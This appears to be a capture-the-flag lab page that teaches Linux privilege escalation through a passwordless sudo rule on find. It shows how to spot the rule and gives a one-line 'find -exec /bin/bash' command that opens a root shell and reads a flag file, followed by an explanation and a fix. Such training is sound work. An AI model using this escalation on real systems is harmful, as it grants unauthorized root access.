# C03 · Station A — sudo find · ★☆☆☆

> [[Chapter-03-Overview]] · Next: [[C03-Station-B-Writable-Sudo-Script]]
> Host: `target-sudo`

`sudo -l` lets you run `find` as root with no password. `find -exec` starts a shell.

## Spot it

```bash
sudo -l
```

Look for `(ALL) NOPASSWD: /usr/bin/find`.

## Do it

```bash
sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/bash \;
id
cat /root/flag.txt
```

The same `find` without `sudo` is only labuser1. The sudo rule is what makes it root.

## Why

Sudo runs `find` as root because the rule names that binary. `-exec` is `find`'s feature for running another program. That program is root too.

## Fix

Do not grant sudo on `find`. If someone must search as root, give them a script that calls `find` with a fixed path and no `-exec`.
